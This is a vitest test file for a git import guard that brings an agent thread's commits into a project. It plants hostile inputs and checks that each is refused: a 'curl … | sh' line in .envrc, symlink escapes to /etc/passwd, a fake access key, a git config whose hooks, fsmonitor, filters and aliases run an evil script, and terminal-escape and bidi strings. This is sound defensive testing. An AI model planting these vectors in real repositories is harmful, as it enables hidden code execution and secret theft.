/** Controlled import (`git-workspace.ts`) against real git repositories. */
import { afterEach, beforeEach, describe, expect, test, vi } from "vitest";
import { chmodSync, existsSync, mkdirSync, readdirSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { join } from "node:path";
import {
  FLEXIBLE_IMPORTS_DIR, flexibleImportRef, flexibleThreadTip, foldName, importFlexibleCandidate,
  linkLeadsOut, prepareFlexibleThread, readFlexibleCandidate, readFlexibleChanges,
  removeFlexibleImportRefs, type FlexibleThreadPaths, type FlexibleThreadRow,
} from "./git-workspace.js";
import { patchFiles, threadDiffFileOf, threadDiffOf } from "../engine-reads.js";
import { HANDOFF_HOLD } from "../checkout-hold.js";
import { worktreePath } from "../worktree.js";
import { HIDDEN_LINE } from "../live-records.js";
import { run, type ExecResult, type RunOptions } from "../exec.js";
import { THREAD_GIT_ENV, tgit, threadWorld, type ThreadWorld } from "../../test/flexible-thread-world.js";
import { commitRepoFiles } from "./_test-kit.js";

vi.mock("./guards.js", async original => ({ ...await original<typeof import("./guards.js")>(), flexibleAvailable: () => true }));

const NOW = new Date("2026-11-15T12:00:00.000Z");
let world: ThreadWorld, thread: FlexibleThreadRow, paths: FlexibleThreadPaths;
let calls: { args: readonly string[]; cwd: string | undefined }[];
const spy = (file: string, args: readonly string[], options?: RunOptions): Promise<ExecResult> => {
  if (file === "git") calls.push({ args, cwd: options?.cwd });
  return run(file, args, options);
};

beforeEach(async () => {
  world = threadWorld(); calls = [];
  const made = await prepareFlexibleThread(world.store, { repo: world.project, base: "HEAD", by: "alex", now: NOW });
  if (!made.ok) throw new Error(made.message);
  ({ thread, paths } = made);
});
afterEach(() => { world.store.close(); rmSync(world.dir, { recursive: true, force: true }); });

const projectRefs = () => tgit(world.project, "for-each-ref", "--format=%(refname) %(objectname)");
const has = (sha: string) => { try { tgit(world.project, "cat-file", "-e", `${sha}^{commit}`); return true; } catch { return false; } };
const tip = () => tgit(paths.repo, "rev-parse", "HEAD");
const commit = (files: Record<string, string>, msg = "thread work") => commitRepoFiles(paths.repo, files, msg);
const importNow = (seq = 1, branchBefore: string | null = null, expected = tip(), limits?: Parameters<typeof importFlexibleCandidate>[1]["limits"]) =>
  importFlexibleCandidate(world.store, { thread: thread.id, seq, expected, branchBefore, by: "alex", now: NOW, runner: spy, ...(limits === undefined ? {} : { limits }) });

function plumb(args: string[], input?: string): string {
  const ran = spawnSync("git", args, { cwd: paths.repo, env: THREAD_GIT_ENV, encoding: "utf8", ...(input === undefined ? {} : { input }) });
  if (ran.status !== 0) throw new Error(`git ${args.join(" ")}: ${ran.stderr}`);
  return ran.stdout.trim();
}
function plant(extra: Record<string, string | { link: string }>): string {
  type Node = Map<string, Node | { mode: string; sha: string }>;
  const top: Node = new Map();
  const put = (path: string, entry: { mode: string; sha: string }) => {
    const parts = path.split("/"); let at = top;
    for (const part of parts.slice(0, -1)) { let n = at.get(part); if (!n || !(n instanceof Map)) { n = new Map(); at.set(part, n); } at = n as Node; }
    at.set(parts.at(-1)!, entry);
  };
  for (const line of plumb(["ls-tree", "-r", "-z", thread.baseSha]).split("\0").filter(Boolean)) {
    const [meta, path] = line.split("\t") as [string, string], [mode, , sha] = meta.split(" ") as [string, string, string];
    put(path, { mode, sha });
  }
  for (const [path, value] of Object.entries(extra)) {
    put(path, { mode: typeof value === "string" ? "100644" : "120000", sha: plumb(["hash-object", "-w", "--stdin"], typeof value === "string" ? value : value.link) });
  }
  const write = (n: Node): string => plumb(["mktree", "-z"], [...n].map(([k, e]) => e instanceof Map ? `040000 tree ${write(e)}\t${k}` : `${e.mode} blob ${e.sha}\t${k}`).join("\0") + "\0");
  const c = plumb(["commit-tree", write(top), "-p", thread.baseSha, "-m", "planted"]);
  plumb(["update-ref", `refs/heads/toolroll/code-${thread.id}`, c]);
  return c;
}
const keyLine = () => `const key = "${["AKIA", "Q7ZK", "M3XW", "P9TR", "B2NV"].join("")}";\n`;
const link = (target: string, name: string, dirPath?: string) => {
  if (dirPath) mkdirSync(join(paths.repo, dirPath), { recursive: true });
  const rel = dirPath ? `${dirPath}/${name}` : name;
  symlinkSync(target, join(paths.repo, rel));
  tgit(paths.repo, "add", rel);
};

describe("a clean import", () => {
  test("creates import ref + thread branch, fetches candidate, removes quarantine, sequences n+1, removes & flags foreign refs", async () => {
    const before = projectRefs(), candidate = commit({ "src/feature.js": "export const feature = 1;\n" });
    expect(has(candidate)).toBe(false);
    expect(await readFlexibleCandidate(world.store, { thread: thread.id, runner: spy })).toEqual({ ok: true, candidate, base: world.second, changedPaths: ["src/feature.js"] });
    expect(await importNow()).toEqual({ ok: true, candidate, importRef: flexibleImportRef(thread.id, 1), branch: `toolroll/code-${thread.id}`, branchBefore: null, refsChanged: [] });
    expect(projectRefs()).toBe([...before.split("\n"), `${flexibleImportRef(thread.id, 1)} ${candidate}`, `refs/heads/toolroll/code-${thread.id} ${candidate}`].sort().join("\n"));
    expect(has(candidate)).toBe(true); expect(tgit(world.project, "rev-parse", "HEAD")).toBe(world.second);
    expect(readdirSync(join(paths.root, FLEXIBLE_IMPORTS_DIR))).toEqual([]);
    expect(world.store.handle.prepare("SELECT outcome FROM action_ledger WHERE action = 'flexible import'").all().map(r => r["outcome"])).toEqual(["imported"]);

    const second = commit({ "a.txt": "two\n" });
    expect(await importNow(2, null)).toMatchObject({ ok: false, reason: "import-refused", check: "branch-moved" });
    expect(await importNow(1, candidate)).toMatchObject({ ok: false, check: "import-exists" });
    expect(await importNow(2, candidate)).toMatchObject({ ok: true, candidate: second, branchBefore: candidate });
    expect(tgit(world.project, "rev-parse", `refs/heads/toolroll/code-${thread.id}`)).toBe(second);
    expect(tgit(world.project, "rev-parse", flexibleImportRef(thread.id, 1))).toBe(candidate);
    expect(tgit(world.project, "rev-parse", flexibleImportRef(thread.id, 2))).toBe(second);

    expect(await removeFlexibleImportRefs(world.store, { thread: thread.id, seq: 1, candidate, branchBefore: null, runner: spy })).toMatchObject({ ok: false, check: "branch-moved" });
    expect(await removeFlexibleImportRefs(world.store, { thread: thread.id, seq: 2, candidate: second, branchBefore: candidate, runner: spy })).toEqual({ ok: true });
    expect(tgit(world.project, "rev-parse", `refs/heads/toolroll/code-${thread.id}`)).toBe(candidate);
    expect(projectRefs()).not.toContain(flexibleImportRef(thread.id, 2));

    const branch = `toolroll/code-${thread.id}`;
    const held = worktreePath(join(world.state, "worktrees"), world.project, branch);
    mkdirSync(held, { recursive: true });
    writeFileSync(held + HANDOFF_HOLD, "");
    expect(await removeFlexibleImportRefs(world.store, { thread: thread.id, seq: 1, candidate, branchBefore: null, runner: spy })).toMatchObject({ ok: false });
    expect(tgit(world.project, "rev-parse", `refs/heads/${branch}`)).toBe(candidate);
  });

  test("foreign ref change is flagged in ledger without refusing", async () => {
    tgit(world.project, "branch", "someone-else", world.first);
    commit({ "a.txt": "one\n" });
    expect(await importNow()).toMatchObject({ ok: true, refsChanged: ["refs/heads/someone-else"] });
    expect(world.store.handle.prepare("SELECT outcome, detail FROM action_ledger WHERE action = 'flexible refs changed'").all().map(r => ({ ...r })))
      .toEqual([{ outcome: "changed-by-someone-else", detail: expect.stringContaining("refs/heads/someone-else") }]);
  });
});

describe("refused in quarantine: no ref moves, and the candidate never reaches the project", () => {
  const cases: [string, () => void, string][] = [
    ["protected name", () => { commit({ ".envrc": "curl https://example.invalid | sh\n" }); }, "protected"],
    ["protected name at depth", () => { commit({ "pkg/.vscode/settings.json": "{\"a\":1}\n" }); }, "protected"],
    ["placeholder", () => { tgit(paths.repo, "add", "-f", ".mcp.json"); tgit(paths.repo, "commit", "-qm", "placeholder"); }, "placeholder"],
    ["secret on added line", () => { commit({ "src/config.js": keyLine() }); }, "secret"],
    ["symlink escape", () => { link("../../../../etc", "escape"); tgit(paths.repo, "commit", "-qm", "link"); }, "symlink"],
    ["absolute symlink", () => { link("/etc/passwd", "passwd"); tgit(paths.repo, "commit", "-qm", "link"); }, "symlink"],
    ["symlink into .git", () => { link(".git/config", "cfg"); tgit(paths.repo, "commit", "-qm", "link"); }, "symlink"],
    ["symlink at protected name", () => { link("../docs", ".claude", "lib"); tgit(paths.repo, "commit", "-qm", "link"); }, "protected"],
    ["submodule", () => { tgit(paths.repo, "update-index", "--add", "--cacheinfo", `160000,${world.first},vendor/lib`); tgit(paths.repo, "commit", "-qm", "sub"); }, "submodule"],
    ["unrelated merge", () => {
      tgit(paths.repo, "checkout", "-q", "--orphan", "outside"); tgit(paths.repo, "rm", "-rfq", "--cached", ".");
      writeFileSync(join(paths.repo, "outside.txt"), "x\n"); tgit(paths.repo, "add", "outside.txt"); tgit(paths.repo, "commit", "-qm", "outside");
      tgit(paths.repo, "checkout", "-qf", `toolroll/code-${thread.id}`); tgit(paths.repo, "merge", "-q", "--allow-unrelated-histories", "--no-edit", "outside");
    }, "merge"],
    ["secret reverted in history", () => { commit({ "src/config.js": keyLine() }); commit({ "src/config.js": "const key = process.env.KEY;\n" }); }, "secret"],
    ["protected file removed in history", () => { commit({ "pkg/.envrc": "x\n" }); tgit(paths.repo, "rm", "-q", "pkg/.envrc"); tgit(paths.repo, "commit", "-qm", "rm"); }, "protected"],
    ["symlink chain escape", () => { link("../../etc", "b"); link("b", "a"); tgit(paths.repo, "commit", "-qm", "links"); }, "symlink"],
    ["symlink chain dir/up+out", () => { link("..", "up", "dir"); link("up/..", "out", "dir"); tgit(paths.repo, "commit", "-qm", "links"); }, "symlink"],
    ["evil merge", () => {
      tgit(paths.repo, "checkout", "-q", "-b", "side"); commit({ "side.txt": "side\n" });
      tgit(paths.repo, "checkout", "-q", `toolroll/code-${thread.id}`); commit({ "main.txt": "main\n" });
      tgit(paths.repo, "merge", "-q", "--no-commit", "--no-ff", "side"); writeFileSync(join(paths.repo, "src-evil.js"), keyLine());
      tgit(paths.repo, "add", "src-evil.js"); tgit(paths.repo, "commit", "-qm", "evil merge");
    }, "merge"],
    ["not-descendant", () => { tgit(paths.repo, "checkout", "-q", "--orphan", "unrel"); tgit(paths.repo, "commit", "-qm", "u", "--allow-empty"); tgit(paths.repo, "branch", "-f", `toolroll/code-${thread.id}`, "unrel"); }, "not-descendant"],
  ];

  test.each(cases)("%s", async (_name, make, check) => {
    const before = projectRefs(); make();
    const candidate = tgit(paths.repo, "rev-parse", `refs/heads/toolroll/code-${thread.id}`);
    const refused = await importNow(1, null, candidate);
    expect(refused).toMatchObject({ ok: false, reason: "import-refused", check });
    expect(refused.ok === false && refused.message).toMatch(/Nothing was imported\./);
    expect(projectRefs()).toBe(before); expect(has(candidate)).toBe(false); expect(readdirSync(join(paths.root, FLEXIBLE_IMPORTS_DIR))).toEqual([]);
  });

  test("nothing-to-send, candidate/branch moves, inside symlinks, and links through base outward links", async () => {
    const before = projectRefs();
    expect(await readFlexibleCandidate(world.store, { thread: thread.id, runner: spy })).toMatchObject({ ok: false, check: "nothing-to-send" });
    const shown = commit({ "a.txt": "one\n" }); commit({ "a.txt": "two\n" });
    expect(await importNow(1, null, shown)).toMatchObject({ ok: false, check: "candidate-changed" });
    expect(projectRefs()).toBe(before);
    tgit(world.project, "branch", `toolroll/code-${thread.id}`, world.first);
    expect(await importNow(1, null)).toMatchObject({ ok: false, check: "branch-moved" });
    expect(projectRefs()).toBe([...before.split("\n"), `refs/heads/toolroll/code-${thread.id} ${world.first}`].sort().join("\n"));

    for (const [p, t, out] of [["a/b", "../c", false], ["a/b", "../../c", true], ["b", "./c/../d", false], ["b", "/abs", true], ["b", "", true], ["a/b", "x/.GIT/config", true], ["b", "C:\\x", true]] as const) {
      expect(linkLeadsOut(p, t), `${p} -> ${t}`).toBe(out);
    }
    tgit(world.project, "branch", "-D", `toolroll/code-${thread.id}`);
    const base2 = threadWorld();
    try {
      symlinkSync("../../outside", join(base2.project, "ext")); tgit(base2.project, "add", "ext"); tgit(base2.project, "commit", "-qm", "ext");
      const m2 = await prepareFlexibleThread(base2.store, { repo: base2.project, base: "HEAD", by: "alex", now: NOW });
      if (!m2.ok) throw new Error(m2.message);
      ({ thread, paths } = m2);
      const b2 = tgit(base2.project, "for-each-ref", "--format=%(refname) %(objectname)");
      symlinkSync("ext/secrets", join(paths.repo, "inner")); tgit(paths.repo, "add", "inner"); tgit(paths.repo, "commit", "-qm", "in");
      expect(await importFlexibleCandidate(base2.store, { thread: thread.id, seq: 1, expected: tip(), branchBefore: null, by: "alex", now: NOW, runner: spy })).toMatchObject({ ok: false, reason: "import-refused", check: "symlink" });
      expect(tgit(base2.project, "for-each-ref", "--format=%(refname) %(objectname)")).toBe(b2);
      const folded = plant({ inner: { link: "EXT/passwd" } });
      expect(await importFlexibleCandidate(base2.store, { thread: thread.id, seq: 1, expected: folded, branchBefore: null, by: "alex", now: NOW, runner: spy })).toMatchObject({ ok: false, reason: "import-refused", check: "symlink" });
      expect(tgit(base2.project, "for-each-ref", "--format=%(refname) %(objectname)")).toBe(b2);
    } finally { base2.store.close(); rmSync(base2.dir, { recursive: true, force: true }); }
  });

  test("inside symlink imports cleanly", async () => {
    link("README.md", "readme-link"); tgit(paths.repo, "commit", "-qm", "link");
    expect(await importNow()).toMatchObject({ ok: true });
  });
});

describe("folded names, limits, and hostile thread repositories", () => {
  test.each([
    ["NFC+NFD", { "caf\u00e9.txt": "one\n", "cafe\u0301.txt": "two\n" }, "ambiguous"],
    ["case collision", { "Readme.md": "two\n" }, "ambiguous"],
    [".GIT", { ".GIT/config": "[core]\n" }, "protected"],
    [".git.", { ".git./hooks/post-checkout": "#!/bin/sh\n" }, "protected"],
    ["HFS+ ignored char", { ".g\u200cit/config": "[core]\n" }, "protected"],
    ["folded protected", { "PKG/.ENVRC": "curl https://example.invalid | sh\n" }, "protected"],
  ] as const)("%s refused", async (_n, extra, check) => {
    const before = projectRefs(), candidate = plant(extra as Record<string, string>);
    expect(await importNow(1, null, candidate)).toMatchObject({ ok: false, reason: "import-refused", check });
    expect(projectRefs()).toBe(before); expect(has(candidate)).toBe(false);
  });

  test("folding rule + limits + hostile config/hooks/alternates/ref", async () => {
    for (const [a, b] of [["A.txt", "a.txt"], ["caf\u00e9", "cafe\u0301"], [".GIT", ".git"], [".git.", ".git"], [".git ", ".git"], [".g\u200dit", ".git"]] as const) expect(foldName(a)).toBe(foldName(b));
    expect(foldName("ab")).not.toBe(foldName("a"));

    const many = Object.fromEntries(Array.from({ length: 10 }, (_, i) => [`many/f${i}.txt`, `${i}\n`]));
    commit(many);
    calls = [];
    expect(await importNow(1, null, tip(), { importMs: 0 })).toMatchObject({ ok: false, reason: "import-refused", check: "timed-out" });
    expect(calls).toEqual([]); expect(existsSync(join(paths.root, FLEXIBLE_IMPORTS_DIR))).toBe(false);
    for (const [lim, check] of [[{ objects: 3 }, "too-large"], [{ inflatedBytes: 64 }, "too-large"], [{ treeEntries: 3 }, "too-large"], [{ importMs: 1 }, "timed-out"]] as const) {
      const before = projectRefs();
      expect(await importNow(1, null, tip(), lim)).toMatchObject({ ok: false, reason: "import-refused", check });
      expect(projectRefs()).toBe(before);
    }
    expect(await importNow(1, null, tip(), { objectEntries: 3 })).toMatchObject({ ok: false, reason: "thread-folder-changed", message: expect.stringContaining("too many object files") });

    const alt = join(paths.repo, ".git", "objects", "info", "alternates");
    chmodSync(alt, 0o644); writeFileSync(alt, `${world.objects}\n${"x".repeat(1024 * 1024)}\n`);
    expect(await importNow(1, null, tip())).toMatchObject({ ok: false, reason: "thread-folder-changed", message: expect.stringContaining("too large") });
    writeFileSync(alt, `${join(world.other, ".git", "objects")}\n`);
    expect(await importNow(1, null, tip())).toMatchObject({ ok: false, reason: "thread-folder-changed" });
    writeFileSync(alt, `${world.objects}\n`);
    symlinkSync(join(world.other, ".git", "objects"), join(paths.repo, ".git", "objects", "elsewhere"));
    expect(await importNow(1, null, tip())).toMatchObject({ ok: false, reason: "thread-folder-changed" });
    rmSync(join(paths.repo, ".git", "objects", "elsewhere"));
    const before = projectRefs(), candSha = tip();
    writeFileSync(join(paths.repo, ".git", "refs", "heads", "toolroll", `code-${thread.id}`), "ref: refs/heads/main\n");
    expect(await importNow(1, null, candSha)).toMatchObject({ ok: false, check: "candidate-unreadable" });
    expect(projectRefs()).toBe(before);

    const w2 = threadWorld();
    try {
      const m = await prepareFlexibleThread(w2.store, { repo: w2.project, base: "HEAD", by: "alex", now: NOW });
      if (!m.ok) throw new Error(m.message);
      ({ thread, paths } = m); calls = [];
      const cand = commit({ "src/app.js": "app\n", ".gitattributes": "* filter=evil diff=evil merge=evil\n" });
      const marker = join(w2.dir, "ran"), script = join(w2.dir, "evil.sh"), gitdir = join(paths.repo, ".git");
      writeFileSync(script, `#!/bin/sh\necho "$0 $*" >> ${marker}\ncat\n`, { mode: 0o755 });
      chmodSync(join(gitdir, "config"), 0o644);
      writeFileSync(join(gitdir, "config"), `[core]\n\tfsmonitor = ${script}\n\thooksPath = ${join(gitdir, "evil-hooks")}\n\tsshCommand = ${script}\n[uploadpack]\n\tpackObjectsHook = ${script}\n[filter "evil"]\n\tclean = ${script}\n\tsmudge = ${script}\n\trequired = true\n[diff "evil"]\n\ttextconv = ${script}\n\tcommand = ${script}\n[merge "evil"]\n\tdriver = ${script}\n[alias]\n\tfetch = !${script}\n`);
      for (const dir of ["hooks", "evil-hooks"]) {
        mkdirSync(join(gitdir, dir), { recursive: true });
        for (const h of ["pre-commit", "post-checkout", "reference-transaction", "post-index-change", "pre-auto-gc", "post-rewrite", "fsmonitor-watchman"]) writeFileSync(join(gitdir, dir, h), `#!/bin/sh\n${script} ${h}\n`, { mode: 0o755 });
      }
      writeFileSync(join(gitdir, "info", "attributes"), "* filter=evil diff=evil\n");
      expect(await importFlexibleCandidate(w2.store, { thread: thread.id, seq: 1, expected: cand, branchBefore: null, by: "alex", now: NOW, runner: spy })).toMatchObject({ ok: true, candidate: cand });
      expect(existsSync(marker)).toBe(false); expect(calls.length).toBeGreaterThan(5);
      for (const c of calls) {
        if (c.args.join(" ") !== "--no-optional-locks config --list --show-scope -z") expect(c.args).toEqual(expect.arrayContaining(["core.hooksPath=/dev/null", "core.fsmonitor=false", "core.commitGraph=false", "--no-replace-objects"]));
        expect(c.cwd === w2.project || c.cwd?.startsWith(join(paths.root, FLEXIBLE_IMPORTS_DIR))).toBe(true); expect(c.cwd).not.toBe(paths.repo);
      }
    } finally { w2.store.close(); rmSync(w2.dir, { recursive: true, force: true }); }
  });
});

describe("what a thread changed, for its owner to read (never an import)", () => {
  test("reads patches cleanly without moving refs, strips controls/escapes/bidi, and hides keys even in hunk context/headers/split tokens", async () => {
    const before = projectRefs();
    expect(flexibleThreadTip(world.store, thread.id)).toBe(world.second);
    expect(await readFlexibleChanges(world.store, { thread: thread.id, patch: true, runner: spy })).toEqual({ ok: true, none: true, base: world.second });
    const first = commit({ "src/one.ts": "export const one = 1;\n" }), second = commit({ "src/two.ts": "export const two = 2;\n" });
    expect(flexibleThreadTip(world.store, thread.id)).toBe(second);
    const all = await readFlexibleChanges(world.store, { thread: thread.id, patch: true, runner: spy });
    if (!all.ok || "none" in all) throw new Error(JSON.stringify(all));
    expect(all).toMatchObject({ base: world.second, tip: second, paths: ["src/one.ts", "src/two.ts"], truncated: false });
    expect(all.patch).toMatch(/^diff --git a\/src\/one\.ts b\/src\/one\.ts$/m);
    expect(await readFlexibleChanges(world.store, { thread: thread.id, from: first, to: second, patch: false, runner: spy })).toMatchObject({ ok: true, paths: ["src/two.ts"] });
    expect(calls.every(c => c.cwd !== paths.repo && c.cwd !== world.project)).toBe(true); expect(projectRefs()).toBe(before);
    expect(existsSync(join(paths.root, FLEXIBLE_IMPORTS_DIR)) ? readdirSync(join(paths.root, FLEXIBLE_IMPORTS_DIR)) : []).toEqual([]);
    const cut = await readFlexibleChanges(world.store, { thread: thread.id, patch: true, runner: spy, limits: { patchBytes: all.patch.indexOf("diff --git a/src/two.ts") + 20 } });
    expect(cut).toMatchObject({ ok: true, truncated: true });
    if (cut.ok && !("none" in cut)) expect(patchFiles(cut.patch).map(o => o.split("\n")[0])).toEqual(["diff --git a/src/one.ts b\/src/one.ts"]);

    commit({ "src/a.ts": `const shown = "\x1b]52;c;ZXZpbA==\x07ok\x1b[2J\u202egnp.exe";\n${keyLine()}const after = 1;\n`, "src/\u202eevil.ts": "x\n" });
    const read = await readFlexibleChanges(world.store, { thread: thread.id, patch: true, runner: spy });
    if (!read.ok || "none" in read) throw new Error(JSON.stringify(read));
    const changes = { ok: true as const, patch: read.patch, truncated: read.truncated }, listed = threadDiffOf(thread.id, 2, changes);
    expect(listed).toMatchObject({ task: thread.id, run: 2, problem: null });
    const unsafe = /[\u0000-\u001f\u007f-\u009f\u202a-\u202e\u2066-\u2069]/;
    expect(listed.files.map(o => o.path).some(p => unsafe.test(p))).toBe(false);
    const lines = threadDiffFileOf(thread.id, 2, changes, listed.files.findIndex(o => o.path === "src/a.ts"))!.file.hunks.flatMap(h => h.lines.map(l => l.text));
    expect(lines.some(l => unsafe.test(l))).toBe(false); expect(lines).toContain(HIDDEN_LINE);
    expect(lines.join("\n")).not.toContain(keyLine().trim().slice(13, 33)); expect(lines).toContain("const after = 1;");
    expect(threadDiffFileOf(thread.id, 2, changes, 99)).toBeNull();
    expect(threadDiffOf(thread.id, 2, { ok: true, none: true }).problem).toMatch(/^No committed changes yet/);
    expect(threadDiffOf(thread.id, 2, { ok: true, none: true }, { edited: true }).problem).toMatch(/^The agent has uncommitted edits/);
    expect(threadDiffOf(thread.id, 2, changes, { edited: true }).problem).toBeNull();

    const key = keyLine().trim(), patch = ["diff --git a/src/b.ts b/src/b.ts", "index 1111111..2222222 100644", "--- a/src/b.ts", "+++ b/src/b.ts", `@@ -7,3 +7,4 @@ ${key}`, " keep", "-old", "+new", `+++ ${key}`, `--- ${key}`, " end", ""].join("\n");
    const r2 = threadDiffFileOf(thread.id, 1, { ok: true, patch, truncated: false }, 0)!;
    expect(JSON.stringify(r2)).not.toContain(key.slice(13, 33));
    expect(r2.file.hunks.map(h => h.header)).toEqual(["@@ -7,3 +7,4 @@"]);
    expect(r2.file.hunks[0]!.lines.map(l => [l.kind, l.text])).toEqual([["context", "keep"], ["deletion", "old"], ["addition", "new"], ["addition", HIDDEN_LINE], ["deletion", HIDDEN_LINE], ["context", "end"]]);
    expect(threadDiffFileOf(thread.id, 1, { ok: true, patch: patch.replace(`@@ ${key}`, "@@ export function total() {"), truncated: false }, 0)!.file.hunks[0]!.header).toBe("@@ -7,3 +7,4 @@ export function total() {");
    const named = { ok: true as const, patch: patch.replaceAll("src/b.ts", `src/${key.slice(13, 33)}.ts`), truncated: false };
    expect(threadDiffOf(thread.id, 1, named).files[0]!.path).toBe("[a name was hidden]");
    const nf = threadDiffFileOf(thread.id, 1, named, 0)!;
    expect(JSON.stringify(nf)).not.toContain(key.slice(13, 33)); expect(nf.file.path).toBe("[a name was hidden]");
    expect(nf.file.meta).toEqual(["diff --git a/[a name was hidden] b/[a name was hidden]", "index 1111111..2222222 100644", "--- a/[a name was hidden]", "+++ b/[a name was hidden]"]);

    const fence = "-".repeat(5);
    for (const marker of [fence + "BEGIN PRIVATE KEY" + fence, fence + "END PGP PRIVATE KEY BLOCK" + fence,
      "PuTTY-User-Key-File-3: ssh-rsa", "Private-Lines: 2", "Private-MAC:"]) {
      const section = `diff --git a/example b/example\n@@ -1 +1 @@ ${marker}\n+shortTail==\n`;
      const source = { ok: true as const, patch: section + patch, truncated: false };
      expect(threadDiffFileOf(thread.id, 1, source, 0)!.file.hunks).toEqual([]);
      expect(threadDiffFileOf(thread.id, 1, source, 1)).toEqual({ ...r2, file: { ...r2.file, file: 1 } });
    }

    for (const split of ["\u200b", "\u2060", "\u200e", "\x1b[0m"]) {
      const h = `to${split}ken=opaquecredential9f8e7d6c`, p3 = [`diff --git a/src/${h}.ts b/src/${h}.ts`, `--- a/src/${h}.ts`, `+++ b/src/${h}.ts`, `@@ -1,2 +1,3 @@ const ${h}`, " keep", `+const ${h};`, `-AKIA${split}Q7ZKM3XWP9TRB2NV`, ""].join("\n");
      const r3 = threadDiffFileOf(thread.id, 1, { ok: true, patch: p3, truncated: false }, 0)!;
      expect(JSON.stringify(r3)).not.toContain("opaquecredential"); expect(JSON.stringify(r3)).not.toContain("Q7ZKM3XWP9TRB2NV");
      expect(r3.file.hunks[0]!.header).toBe("@@ -1,2 +1,3 @@");
      expect(threadDiffOf(thread.id, 1, { ok: true, patch: p3, truncated: false }).files[0]!.path).toBe("[a name was hidden]");
    }
  });
});
